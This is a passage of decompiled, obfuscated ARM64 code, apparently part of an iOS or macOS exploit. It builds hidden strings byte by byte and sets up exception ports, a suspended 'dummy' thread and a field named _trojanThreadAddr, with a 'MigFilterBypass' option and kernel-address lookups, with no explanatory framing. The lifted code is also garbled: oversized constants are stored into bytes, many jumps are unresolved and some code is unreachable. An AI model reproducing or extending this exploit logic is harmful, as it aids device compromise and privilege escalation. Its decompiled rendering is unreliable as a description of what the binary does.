    *(uint8_t *)(0x101fa0870 + 0x21) = (0x4a & ~ 0x99) | 0x91;  /* 0x1013c6f38 */
    *(uint8_t *)(0x101fa0870 + 0x22) = (0x76 & ~ 0x56) | 0x0;  /* 0x1013c6f54 */
    *(uint8_t *)(0x101fa0870 + 0x23) = 0x62;  /* 0x1013c6f64 */
    *(uint8_t *)(0x101fa0870 + 0x24) = 0xbbbbbb75;  /* 0x1013c6f70 */
    *(uint8_t *)(0x101fa0870 + 0x25) = 0xffffff74;  /* 0x1013c6f7c */
    *(uint8_t *)(0x101fa0870 + 0x26) = 0xda | (0x25 & ~ 0xfa);  /* 0x1013c6f9c */
    *(uint8_t *)(0x101fa0870 + 0x27) = 0x74;  /* 0x1013c6fac */
    *(uint8_t *)(0x101fa0870 + 0x28) = 0x68;  /* 0x1013c6fbc */
    *(uint8_t *)(0x101fa0870 + 0x29) = 0x6f;  /* 0x1013c6fd0 */
    *(uint8_t *)(0x101fa0870 + 0x2a) = 0x73;  /* 0x1013c6fdc */
    *(uint8_t *)(0x101fa0870 + 0x2b) = (0x51 & ~ 0x71) | 0x20;  /* 0x1013c6ff0 */
    *(uint8_t *)(0x101fa0870 + 0x2c) = (0xb4 & ~ 0xf7) | 0x43 ^ 0x2f;  /* 0x1013c700c */
    *(uint8_t *)(0x101fa0870 + 0x2d) = 0x71;  /* 0x1013c7020 */
    *(uint8_t *)(0x101fa0870 + 0x2e) = 0x75;  /* 0x1013c702c */
    *(uint8_t *)(0x101fa0870 + 0x2f) = (0x6e & ~ 0xf) | 0x1 ^ 0xf;  /* 0x1013c7054 */
    *(uint8_t *)(0x101fa0870 + 0x30) = 0x9d & (0x76 | ~ 0x15);  /* 0x1013c706c */
    *(uint8_t *)(0x101fa0870 + 0x31) = (0x60 & ~ 0x8) | 0x8;  /* 0x1013c7084 */
    *(uint8_t *)(0x101fa0870 + 0x32) = 0xffffff20;  /* 0x1013c7090 */
    *(uint8_t *)(0x101fa0870 + 0x33) = (0xc6 & ~ 0xa5) | 0x21;  /* 0x1013c70a8 */
    *(uint8_t *)(0x101fa0870 + 0x34) = 0x6f;  /* 0x1013c70b4 */
    *(uint8_t *)(0x101fa0870 + 0x35) = 0x7e;  /* 0x1013c70c8 */
    *(uint8_t *)(0x101fa0870 + 0x36) = 0x74;  /* 0x1013c70d4 */
    *(uint8_t *)(0x101fa0870 + 0x37) = 0x65;  /* 0x1013c70e0 */
    *(uint8_t *)(0x101fa0870 + 0x38) = 0x78;  /* 0x1013c70ec */
    *(uint8_t *)(0x101fa0870 + 0x39) = 0x7d;  /* 0x1013c7100 */
    *(uint8_t *)(0x101fa0870 + 0x3a) = (0xb4 & ~ 0x94) | 0x0;  /* 0x1013c7114 */
    *(uint8_t *)(0x101fa0870 + 0x3b) = 0x9a;  /* 0x1013c7134 */
    *(uint8_t *)(0x101fa0870 + 0x3c) = (0x4b & ~ 0x2a) | 0x20;  /* 0x1013c7148 */
    *(uint8_t *)(0x101fa0870 + 0x3d) = 0x6e;  /* 0x1013c7158 */
    *(uint8_t *)(0x101fa0870 + 0x3e) = 0x6e;  /* 0x1013c7164 */
    *(uint8_t *)(0x101fa0870 + 0x3f) = 0x6f;  /* 0x1013c7178 */
    *(uint8_t *)(0x101fa0870 + 0x40) = 0xfffffffffffffff5;  /* 0x1013c718c */
    /* 0x1013c719c: bfxil w11, w10, #0, #7 */
    *(uint8_t *)(0x101fa0870 + 0x41) = (0x80 & ~ 0xa) ^ 0xaaaaaaaa;  /* 0x1013c71a4 */
    *(uint8_t *)(0x101fa0870 + 0x42) = 0x67;  /* 0x1013c71b0 */
    *(uint8_t *)(0x101fa0870 + 0x43) = 0x65;  /* 0x1013c71bc */
    *(uint8_t *)(0x101fa0870 + 0x44) = 0x6e;  /* 0x1013c71cc */
    *(uint8_t *)(0x101fa0870 + 0x45) = (0xb2 | ~ 0x28) & 0x6d;  /* 0x1013c71e4 */
    *(uint8_t *)(0x101fa0870 + 0x46) = (0xd0 & ~ 0xce) | 0xe ^ 0x6c;  /* 0x1013c7200 */
    *(uint8_t *)(0x101fa0870 + 0x47) = 0x61;  /* 0x1013c720c */
    *(uint8_t *)(0x101fa0870 + 0x48) = 0x83 | (0x6c & ~ 0xe7);  /* 0x1013c7228 */
    *(uint8_t *)(0x101fa0870 + 0x49) = 0x6f;  /* 0x1013c723c */
    *(uint8_t *)(0x101fa0870 + 0x4a) = 0x25;  /* 0x1013c7250 */
    *(uint8_t *)(0x101fa0870 + 0x4b) = 0x61;  /* 0x1013c725c */
    *(uint8_t *)(0x101fa0870 + 0x4c) = (0x50 & ~ 0x22) | 0x22;  /* 0x1013c7278 */
    *(uint8_t *)(0x101fa0870 + 0x4d) = (0xba & ~ 0xa4) | 0x4 ^ 0x73;  /* 0x1013c7290 */
    *(uint8_t *)(0x101fa0870 + 0x4e) = 0x36;  /* 0x1013c729c */
    *(uint8_t *)(0x101fa0870 + 0x4f) = 0xffffffffffffffff;  /* 0x1013c72b0 */
    *(uint8_t *)(0x101fa0870 + 0x50) = 0x90 | (0x4f & ~ 0xd5);  /* 0x1013c72d0 */
    *(uint8_t *)(0x101fa0870 + 0x51) = 0x20;  /* 0x1013c72dc */
    *(uint8_t *)(0x101fa0870 + 0x52) = 0xbf & (0x6a | ~ 0x3a);  /* 0x1013c72fc */
    *(uint8_t *)(0x101fa0870 + 0x53) = 0x55;  /* 0x1013c7314 */
    *(uint8_t *)(0x101fa0870 + 0x54) = 0x43;  /* 0x1013c7324 */
    *(uint8_t *)(0x101fa0870 + 0x55) = (0x5b | ~ 0x84) & 0xa4;  /* 0x1013c7340 */
    *(uint8_t *)(0x101fa0870 + 0x56) = (0xa4 & ~ 0xd5) | 0x51 ^ 0x17;  /* 0x1013c735c */
    *(uint8_t *)(0x101fa0870 + 0x57) = 0x6f;  /* 0x1013c7368 */
    *(uint8_t *)(0x101fa0870 + 0x58) = 0x4 | (0xb9 & ~ 0x34);  /* 0x1013c7388 */
    *(uint8_t *)(0x101fa0870 + 0x59) = 0x20;  /* 0x1013c7398 */
    *(uint8_t *)(0x101fa0870 + 0x5a) = (0x43 & ~ 0x8a) | 0x88 ^ 0x9b;  /* 0x1013c73bc */
    *(uint8_t *)(0x101fa0870 + 0x5b) = 0x7f;  /* 0x1013c73d0 */
    *(uint8_t *)(0x101fa0870 + 0x5c) = (0x52 & ~ 0x12) | 0x0 ^ 0x2d;  /* 0x1013c73f0 */
    *(uint8_t *)(0x101fa0870 + 0x5d) = 0x6f;  /* 0x1013c7400 */
    *(uint8_t *)(0x101fa0870 + 0x5e) = (0x67 & ~ 0x69) | 0x8 ^ 0x7a;  /* 0x1013c7424 */
    *(uint8_t *)(0x101fa0870 + 0x5f) = 0x65;  /* 0x1013c7430 */
    *(uint8_t *)(0x101fa0870 + 0x60) = 0x4b;  /* 0x1013c7448 */
    *(uint8_t *)(0x101fa0870 + 0x61) = 0x61;  /* 0x1013c7454 */
    *(uint8_t *)(0x101fa0870 + 0x62) = 0x6c;  /* 0x1013c7464 */
    *(uint8_t *)(0x101fa0870 + 0x63) = (0x2d | ~ 0xbe) & 0xfe;  /* 0x1013c7478 */
    *(uint8_t *)(0x101fa0870 + 0x64) = 0x2e;  /* 0x1013c7484 */
    *(uint8_t *)(0x101fa0870 + 0x65) = 0x53 | (0xac & ~ 0x53);  /* 0x1013c74ac */
    *(uint8_t *)(0x101fa0940) = 0x70;  /* 0x1013c74c0 */
    *(uint8_t *)(0x101fa0940 + 0x1) = 0xffffff74;  /* 0x1013c74cc */
    *(uint8_t *)(0x101fa0940 + 0x2) = 0x68;  /* 0x1013c74dc */
    *(uint8_t *)(0x101fa0940 + 0x3) = 0x72;  /* 0x1013c74e8 */
    *(uint8_t *)(0x101fa0940 + 0x4) = 0x65;  /* 0x1013c74f4 */
    *(uint8_t *)(0x101fa0940 + 0x5) = (0x4a & ~ 0x2b) | 0x21;  /* 0x1013c7510 */
    *(uint8_t *)(0x101fa0940 + 0x6) = 0x64;  /* 0x1013c751c */
    *(uint8_t *)(0x101fa0940 + 0x7) = (0xde & ~ 0xba) | 0x20 ^ 0x3b;  /* 0x1013c7540 */
    *(uint8_t *)(0x101fa0940 + 0x8) = (0xa5 & ~ 0x11) | 0x10 ^ 0xd9;  /* 0x1013c7564 */
    *(uint8_t *)(0x101fa0940 + 0x9) = 0x61;  /* 0x1013c7574 */
    *(uint8_t *)(0x101fa0940 + 0xa) = 0x63;  /* 0x1013c7584 */
    *(uint8_t *)(0x101fa0940 + 0xb) = 0x68;  /* 0x1013c7590 */
    *(uint8_t *)(0x101fa0940 + 0xc) = 0x5f;  /* 0x1013c75a0 */
    *(uint8_t *)(0x101fa0940 + 0xd) = 0x7e;  /* 0x1013c75b4 */
    *(uint8_t *)(0x101fa0940 + 0xe) = 0x68;  /* 0x1013c75bc */
    *(uint8_t *)(0x101fa0940 + 0xf) = 0x7f;  /* 0x1013c75d0 */
    *(uint8_t *)(0x101fa0940 + 0x10) = 0x65;  /* 0x1013c75e0 */
    *(uint8_t *)(0x101fa0940 + 0x11) = 0x61;  /* 0x1013c75ec */
    *(uint8_t *)(0x101fa0940 + 0x12) = 0x7f;  /* 0x1013c7600 */
    *(uint8_t *)(0x101fa0940 + 0x13) = 0x5f;  /* 0x1013c760c */
    *(uint8_t *)(0x101fa0940 + 0x14) = 0x6e;  /* 0x1013c761c */
    *(uint8_t *)(0x101fa0940 + 0x15) = 0x9 | (0xc6 & ~ 0x49);  /* 0x1013c7634 */
    *(uint8_t *)(0x101fa0940 + 0x16) = 0x2e;  /* 0x1013c7654 */
    *(uint8_t *)(0x101fa0777) = 0x67;  /* 0x1013c7668 */
    *(uint8_t *)(0x101fa0777 + 0x1) = 0x77;  /* 0x1013c7680 */
    *(uint8_t *)(0x101fa0777 + 0x2) = 0x74;  /* 0x1013c768c */
    *(uint8_t *)(0x101fa0777 + 0x3) = 0x70;  /* 0x1013c7698 */
    *(uint8_t *)(0x101fa0777 + 0x4) = 0xffffff69;  /* 0x1013c76a4 */
    *(uint8_t *)(0x101fa0777 + 0x5) = (0x12 | ~ 0x89) & 0xed;  /* 0x1013c76c0 */
    *(uint8_t *)(0x101fa0777 + 0x6) = 0x0;  /* 0x1013c76d0 */
    *(uint64_t *)(0x102083f28) = 0x1;  /* 0x1013c76d8 */
    *(uint64_t *)(frame + 0x98) = sp;  /* 0x1013c76e0 */
    *(uint64_t *)(frame + 0xa0) = frame + 0x0;  /* 0x1013c76e8 */
    *(uint64_t *)(frame + 0x90) = (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20;  /* 0x1013c7734 */
    *(uint64_t *)(frame + 0x88) = (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 - 0x10;  /* 0x1013c7740 */
    *(uint64_t *)(frame + 0x80) = (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 - 0x10 - 0x10;  /* 0x1013c774c */
    *(uint64_t *)(frame + 0x78) = (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 - 0x10 - 0x10 - 0x30;  /* 0x1013c7758 */
    *(uint64_t *)(frame + 0x70) = (frame + 0x0) - 0x160 - 0x40 - 0x80 - 0x40 - 0x80 - 0x160 - 0x10 - 0x110 - 0x20 - 0x10 - 0x10 - 0x30 - 0x20;  /* 0x1013c7764 */
    uint64_t t_776c = sub_1013bdf3c(0x2f, 0x45, 0xba, 0x79, 0x5, 0xd2);  /* 0x1013c776c */
    *(uint64_t *)(frame + 0x724) = t_776c;  /* 0x1013c7770 */
    goto *(dispatch_101fa5200[t_776c]);  /* table 101fa5200, 64 entries; first: 0x1013c7784, 0x1013c780c, 0x1013c77a8, 0x1013c7a8c, 0x1013c77c8, 0x1013c7a8c ... */  /* 0x1013c7780 */
    *(uint64_t *)(frame + 0x704) = (initJ8cV5qN2x == 0x0 ? 1 : 0);  /* 0x1013c7790 */
    if ((initJ8cV5qN2x == 0x0 ) goto L_1013c7a8c;  /* 0x1013c77a4 */
    goto L_1013c77a8;  /* 0x1013c77a4 */
    *(uint64_t *)(frame + 0x6f4) = ((*(uint8_t *)(initJ8cV5qN2x)) == 0x0 ? 1 : 0);  /* 0x1013c77b4 */
    if (((*(uint8_t *)(initJ8cV5qN2x)) == 0x0 ) goto L_1013c7a8c;  /* 0x1013c77c4 */
    goto L_1013c77c8;  /* 0x1013c77c4 */
    uint64_t t_77c8 = sub_1013ff120(-1, 0x45, 0xba, 0x79, 0x5, 0xd2);  /* 0x1013c77c8 */
    *(uint64_t *)(frame + 0x6e4) = t_77c8;  /* 0x1013c77cc */
    goto *(dispatch_101fa5230[t_77c8]);  /* table 101fa5230, 64 entries; first: 0x1013c7864, 0x1013c77e0, 0x1013c77f8, 0x1013c7864, 0x1013c78b8, 0x1013c7884 ... */  /* 0x1013c77dc */
    uint64_t t_77e0 = sub_1013bc260(t_77c8, 0x45, 0xba, 0x79, 0x5, 0xd2);  /* 0x1013c77e0 */
    *(uint64_t *)(frame + 0x6d4) = t_77e0;  /* 0x1013c77e4 */
    goto *(dispatch_101fa5240[t_77e0]);  /* table 101fa5240, 64 entries; first: 0x1013c77f8, 0x1013c7864, 0x1013c78b8, 0x1013c7884, 0x1013c789c, 0x1013c78b8 ... */  /* 0x1013c77f4 */
    goto L_1013c78ac;  /* 0x1013c7808 */
L_1013c780c:;
    if ((*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8))) != (*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8)))) goto L_1013c81c4;  /* 0x1013c7820 */
L_1013c7824:;
    if (((0x0 >> 62) & 1) == 0) goto L_1013c7860;  /* 0x1013c7858 */
L_1013c785c:;
    __builtin_trap();  /* brk ##0xc471 */  /* 0x1013c785c */
L_1013c7860:;
    goto L_1018dae44;  /* 0x1013c7860 */
L_1013c7864:;
    uint64_t t_7864 = sub_101415d48(self, @selector(initP3wK7mT9d:useMigFilterBypass:), 0x101fa0990, useMigFilterBypass, 0x5, 0xd2);  /* 0x1013c7864 */
    self->_liveContainerRuntime = t_7864;  /* 0x1013c786c */
    *(uint64_t *)(frame + 0x6b4) = t_7864;  /* 0x1013c7870 */
    goto *(dispatch_101fa5250[t_7864]);  /* table 101fa5250, 64 entries; first: 0x1013c78b8, 0x1013c7884, 0x1013c789c, 0x1013c78b8, 0x1013c78e4, 0x1013c7a8c ... */  /* 0x1013c7880 */
    uint64_t t_7884 = sub_1013bc260(t_7864, @selector(initP3wK7mT9d:useMigFilterBypass:), 0x101fa0990, useMigFilterBypass, 0x5, 0xd2);  /* 0x1013c7884 */
    *(uint64_t *)(frame + 0x6a4) = t_7884;  /* 0x1013c7888 */
    goto *(dispatch_101fa5260[t_7884]);  /* table 101fa5260, 64 entries; first: 0x1013c789c, 0x1013c78b8, 0x1013c78e4, 0x1013c7a8c, 0x1013c7914, 0x1013c7a8c ... */  /* 0x1013c7898 */
L_1013c78ac:;
    [self setLastError:0x101fa09b0];  /* 0x1013c78b0 */
    goto L_1013c7a88;  /* 0x1013c78b4 */
L_1013c78b8:;
    uint64_t t_78bc = sub_101418fec(initJ8cV5qN2x, @selector(setLastError:), 0x101fa09b0, useMigFilterBypass, 0x5, 0xd2);  /* 0x1013c78bc */
    *(uint64_t *)(frame + 0x684) = (t_78bc == 0x0 ? 1 : 0);  /* 0x1013c78cc */
    if ((t_78bc == 0x0 ) goto L_1013c7a8c;  /* 0x1013c78e0 */
    goto L_1013c78e4;  /* 0x1013c78e0 */
    uint64_t t_78e8 = sub_101418fe8(t_78bc, @selector(setLastError:), 0x101fa09b0, useMigFilterBypass, 0x5, 0xd2);  /* 0x1013c78e8 */
    self->_taskAddr = t_78e8;  /* 0x1013c78f0 */
    *(uint64_t *)(frame + 0x674) = (t_78e8 == 0x0 ? 1 : 0);  /* 0x1013c78fc */
    if ((t_78e8 == 0x0 ) goto L_1013c7a8c;  /* 0x1013c7910 */
    goto L_1013c7914;  /* 0x1013c7910 */
    uint64_t t_7914 = sub_10100caf4(-1, @selector(setLastError:), 0x101fa09b0, useMigFilterBypass, 0x5, 0xd2);  /* 0x1013c7914 */
    *(uint64_t *)(frame + 0xb8) = t_7914;  /* 0x1013c7918 */
    uint64_t t_791c = sub_10100caf4(t_7914, @selector(setLastError:), 0x101fa09b0, useMigFilterBypass, 0x5, 0xd2);  /* 0x1013c791c */
    /* 0x1013c7928: ccmp w0, #0, #4, ne */
    *(uint64_t *)(frame + 0x664) = (t_7914 != 0x0 ? 1 : 0);  /* 0x1013c7930 */
    if ((t_7914 != 0x0 ) goto L_1013c796c;  /* 0x1013c7940 */
    goto L_1013c7944;  /* 0x1013c7940 */
    _mach_port_destruct(*(uint32_t *)(0x101931000), t_7914, 0x0, 0x0);  /* 0x1013c795c */
    goto L_1013c7a7c;  /* 0x1013c7968 */
L_1013c796c:;
    *(uint64_t *)(frame + 0x6c) = *(uint32_t *)(0x101931000);  /* 0x1013c796c */
    uint64_t t_7978 = sub_1013c8990(self->_taskAddr, t_791c, 0x0, 0x0, 0x5, 0xd2);  /* 0x1013c7978 */
    *(uint64_t *)(frame + 0x644) = t_7978;  /* 0x1013c797c */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x500)) + t_7978));  /* unresolved indirect jump */  /* 0x1013c798c */
    goto L_1013c7a58;  /* 0x1013c7990 */
L_1013c7994:;
    uint64_t t_7994 = sub_101419098(t_7978, t_791c, 0x0, 0x0, 0x5, 0xd2);  /* 0x1013c7994 */
    *(uint64_t *)(frame + 0x60) = t_7994;  /* 0x1013c7998 */
    uint64_t t_79a0 = sub_1013c8a70(t_7994, t_7914, 0x0, 0x0, 0x5, 0xd2);  /* 0x1013c79a0 */
    *(uint64_t *)(frame + 0x58) = t_79a0;  /* 0x1013c79a4 */
    uint64_t t_79b0 = sub_1013c8a70(t_7994, *(uint32_t *)(0x101931000), 0x0, 0x0, 0x5, 0xd2);  /* 0x1013c79b0 */
    /* 0x1013c79bc: ccmp x0, #0, #4, ne */
    *(uint64_t *)(frame + 0x624) = (t_79a0 != 0x0 ? 1 : 0);  /* 0x1013c79c4 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x4e0)) + (t_79a0 != 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c79d4 */
    *(uint64_t *)(frame + 0x50) = t_79b0;  /* 0x1013c79d8 */
    *(uint64_t *)(frame + 0x0) = 0;  /* 0x1013c79e0 */
    uint64_t t_79f0 = (uint64_t)_dlsym(-2, 0x101fa0777);  /* 0x1013c79f0 */
    *(uint64_t *)(frame + 0x604) = (t_79f0 == 0x0 ? 1 : 0);  /* 0x1013c79fc */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x4c0)) + (t_79f0 == 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c7a0c */
    *(uint64_t *)(frame + 0x40) = t_79f0;  /* 0x1013c7a1c */
    uint64_t t_7a28 = (uint64_t)_pthread_create_suspended_np(frame + 0x0, 0x0, t_79f0, 0x0);  /* 0x1013c7a28 */
    /* 0x1013c7a38: ccmp x0, #0, #4, eq */
    *(uint64_t *)(frame + 0x5e4) = (t_7a28 != 0x0 ? 1 : 0);  /* 0x1013c7a40 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x4a0)) + (t_7a28 != 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c7a50 */
L_1013c7a58:;
L_1013c7a60:;
    _mach_port_destruct(*(uint32_t *)(0x101931000), t_7914, 0x0, 0x0);  /* 0x1013c7a70 */
L_1013c7a7c:;
    _mach_port_destruct(*(uint32_t *)(0x101931000), *(uint32_t *)(0x101931000), 0x0, 0x0);  /* 0x1013c7a84 */
L_1013c7a88:;
L_1013c7a8c:;
    if ((*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8))) != (*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8)))) goto L_1013c81c4;  /* 0x1013c7aa0 */
L_1013c7aa4:;
    return -1;  /* 0x1013c7ac0 */
    uint64_t t_7ac4 = (uint64_t)_pthread_mach_thread_np(-1);  /* 0x1013c7ac4 */
    *(uint64_t *)(frame + 0x5c4) = (t_7ac4 == 0x0 ? 1 : 0);  /* 0x1013c7ad0 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x480)) + (t_7ac4 == 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c7ae0 */
    *(uint64_t *)(frame + 0x28) = t_7ac4;  /* 0x1013c7aec */
    uint64_t t_7af4 = sub_1013bdff8(t_7994, t_7ac4, 0x0, 0x0, 0x5, 0xd2);  /* 0x1013c7af4 */
    *(uint64_t *)(frame + 0x48) = t_7af4;  /* 0x1013c7af8 */
    uint64_t t_7b0c = sub_1013e5c94(t_7af4 + (*(uint32_t *)(0x1020f87fc)), t_7ac4, 0x0, 0x0, 0x5, 0xd2);  /* 0x1013c7b0c */
    *(uint64_t *)(frame + 0x38) = t_7b0c;  /* 0x1013c7b10 */
    uint64_t t_7b14 = (uint64_t)_mach_thread_self();  /* 0x1013c7b14 */
    *(uint64_t *)(frame + 0x30) = t_7b14;  /* 0x1013c7b20 */
    uint64_t t_7b24 = sub_1013bdff8(t_7994, t_7b14, 0x0, 0x0, 0x5, 0xd2);  /* 0x1013c7b24 */
    *(uint64_t *)(frame + 0x60) = t_7b24;  /* 0x1013c7b28 */
    uint64_t t_7b44 = sub_1013e5cc4((t_7b24 ^ (*(uint32_t *)(0x1020f8810))) + (t_7b24 & (*(uint32_t *)(0x1020f8810))), t_7b14, 0x0, 0x0, 0x5, 0xd2);  /* 0x1013c7b44 */
    /* 0x1013c7b54: ccmp x8, #0, #4, ne */
    /* 0x1013c7b5c: ccmp x8, #0, #4, ne */
    *(uint64_t *)(frame + 0x5a4) = (t_7af4 != 0x0 ? 1 : 0);  /* 0x1013c7b64 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x460)) + (t_7af4 != 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c7b74 */
    _pthread_cancel(*(uint64_t *)(frame + 0x0));  /* 0x1013c7b80 */
    _mach_port_deallocate(*(uint32_t *)(0x101931000), t_7b14, 0x0);  /* 0x1013c7b94 */
    goto L_1013c7a60;  /* 0x1013c7b98 */
L_1013c7b9c:;
    _pthread_cancel(*(uint64_t *)(frame + 0x0));  /* 0x1013c7ba4 */
    goto L_1013c7a58;  /* 0x1013c7ba8 */
L_1013c7bac:;
    *(uint64_t *)(frame + 0x20) = 0;  /* 0x1013c7bb4 */
    _mach_port_deallocate(*(uint32_t *)(*(uint64_t *)(0x101931000 + 0xb0)), t_7b14, 0x0);  /* 0x1013c7bc0 */
    self->_creatingExtraThread = 0;  /* 0x1013c7bc8 */
    self->_firstExceptionPort = t_7914;  /* 0x1013c7bd4 */
    *(uint64_t *)(self + 0x1c) = *(uint32_t *)(0x101931000);  /* 0x1013c7bd4 */
    self->_firstExceptionPortAddr = t_7914;  /* 0x1013c7bdc */
    self->_secondExceptionPortAddr = t_79b0;  /* 0x1013c7bdc */
    self->_dummyThread = *(uint64_t *)(frame + 0x0);  /* 0x1013c7be8 */
    self->_dummyThreadMach = t_7ac4;  /* 0x1013c7bf0 */
    self->_dummyThreadAddr = t_7af4;  /* 0x1013c7bfc */
    self->_dummyThreadTro = t_7b0c;  /* 0x1013c7bfc */
    self->_selfThreadAddr = t_7b24;  /* 0x1013c7c04 */
    self->_selfThreadCtid = 0;  /* 0x1013c7c0c */
    id r_7c20 = [0x4008000000000226 new:0x0];  /* 0x1013c7c20 */
    *(uint64_t *)(frame + 0x60) = r_7c20;  /* 0x1013c7c28 */
    id r_7c38 = [self setThreadList:r_7c20];  /* 0x1013c7c38 */
    _objc_release(r_7c20);  /* 0x1013c7c40 */
    uint64_t t_7c5c = sub_1013e5c94((*(uint32_t *)(0x1020f8870)) + (self->_taskAddr), @selector(setThreadList:), r_7c20, 0x0, 0x5, 0xd2);  /* 0x1013c7c5c */
    *(uint64_t *)(frame + 0x584) = (t_7c5c == 0x0 ? 1 : 0);  /* 0x1013c7c68 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x440)) + (t_7c5c == 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c7c78 */
    *(uint64_t *)(frame + 0x58) = 0;  /* 0x1013c7c7c */
    *(uint64_t *)(frame + 0x60) = 0;  /* 0x1013c7c80 */
    self->_trojanThreadAddr = 0;  /* 0x1013c7c88 */
    *(uint64_t *)(frame + 0x48) = @selector(yH4nL9cP3v:);  /* 0x1013c7c94 */
    *(uint64_t *)(frame + 0x30) = @selector(jF8qR2vL5c:forThread:useMigFilterBypass:);  /* 0x1013c7ca0 */
    *(uint64_t *)(frame + 0x18) = @selector(addObject:);  /* 0x1013c7cb4 */
    *(uint64_t *)(frame + 0x20) = @selector(numberWithUnsignedLongLong:);  /* 0x1013c7cb4 */
L_1013c7cb8:;
    *(uint64_t *)(frame + 0x50) = t_7c5c;  /* 0x1013c7cb8 */
    uint64_t t_7cbc = sub_101418f00(t_7c5c, @selector(setThreadList:), r_7c20, 0x0, 0x5, 0xd2);  /* 0x1013c7cbc */
    *(uint64_t *)(frame + 0x554) = (t_7cbc == 0x0 ? 1 : 0);  /* 0x1013c7cc8 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x410)) + (t_7cbc == 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c7cd8 */
    *(uint64_t *)(frame + 0x524) = (t_7cbc == (self->_taskAddr) ? 1 : 0);  /* 0x1013c7cec */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x3e0)) + (t_7cbc == (self->_taskAddr) ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013c7cfc */
    *(uint64_t *)(frame + 0x494) = 0x1;  /* 0x1013c7d0c */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x350)) + 0x1));  /* unresolved indirect jump */  /* 0x1013c7d1c */
    *(uint64_t *)(frame + 0x38) = 0;  /* 0x1013c7d20 */
    goto L_1013c7f58;  /* 0x1013c7d24 */
L_1013c7d28:;
    *(uint64_t *)(frame + 0x544) = 0x1;  /* 0x1013c7d34 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x400)) + 0x1));  /* unresolved indirect jump */  /* 0x1013c7d44 */
    [self yH4nL9cP3v:useMigFilterBypass];  /* 0x1013c7d54 */
    *(uint64_t *)(frame + 0x58) = 0x1;  /* 0x1013c7d68 */
    /* 0x1013c7d6c: ccmp w8, #3, #0, lt */
    /* 0x1013c7d70: ccmp wzr, #0, #0, lt */
    *(uint64_t *)(frame + 0x444) = 0x0;  /* 0x1013c7d78 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x300)) + 0x0));  /* unresolved indirect jump */  /* 0x1013c7d88 */
    id r_7da0 = [0x0 jF8qR2vL5c:t_7914 forThread:t_7c5c useMigFilterBypass:useMigFilterBypass];  /* 0x1013c7da0 */
    *(uint64_t *)(frame + 0x514) = r_7da0;  /* 0x1013c7da4 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x3d0)) + r_7da0));  /* unresolved indirect jump */  /* 0x1013c7db4 */
    *(uint64_t *)(frame + 0x504) = 0x1;  /* 0x1013c7dc8 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x3c0)) + 0x1));  /* unresolved indirect jump */  /* 0x1013c7dd8 */
    [self yH4nL9cP3v:useMigFilterBypass];  /* 0x1013c7de8 */
    *(uint64_t *)(frame + 0x58) = 0x2;  /* 0x1013c7dfc */
    /* 0x1013c7e00: ccmp w8, #3, #0, lt */
    /* 0x1013c7e04: ccmp wzr, #0, #0, lt */
    *(uint64_t *)(frame + 0x444) = 0x0;  /* 0x1013c7e0c */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x300)) + 0x0));  /* unresolved indirect jump */  /* 0x1013c7e1c */
    [0x0 yH4nL9cP3v:useMigFilterBypass];  /* 0x1013c7e2c */
    *(uint64_t *)(frame + 0x58) = 0x3;  /* 0x1013c7e48 */
    /* 0x1013c7e4c: ccmp w8, #3, #0, lt */
    /* 0x1013c7e50: ccmp wzr, #0, #0, lt */
    *(uint64_t *)(frame + 0x444) = 0x0;  /* 0x1013c7e58 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x300)) + 0x0));  /* unresolved indirect jump */  /* 0x1013c7e68 */
    uint64_t t_7e7c = sub_1013e0ce4(t_7c5c, 0x200001000000f503, useMigFilterBypass, t_7c5c, useMigFilterBypass, 0xd2);  /* 0x1013c7e7c */
    *(uint64_t *)(frame + 0x4e4) = t_7e7c;  /* 0x1013c7e80 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x3a0)) + t_7e7c));  /* unresolved indirect jump */  /* 0x1013c7e90 */
    *(uint64_t *)(frame + 0x4d4) = 0x1;  /* 0x1013c7ea4 */
    goto *(*(uint64_t *)((*(uint64_t *)(t_791c + 0x390)) + 0x1));  /* unresolved indirect jump */  /* 0x1013c7eb4 */
    [self yH4nL9cP3v:useMigFilterBypass];  /* 0x1013c7ec4 */
    *(uint64_t *)(frame + 0x58) = 0x4;  /* 0x1013c7ed8 */
    /* 0x1013c7edc: ccmp w8, #3, #0, lt */
    /* 0x1013c7ee0: ccmp wzr, #0, #0, lt */
    *(uint64_t *)(frame + 0x444) = 0x0;  /* 0x1013c7ee8 */
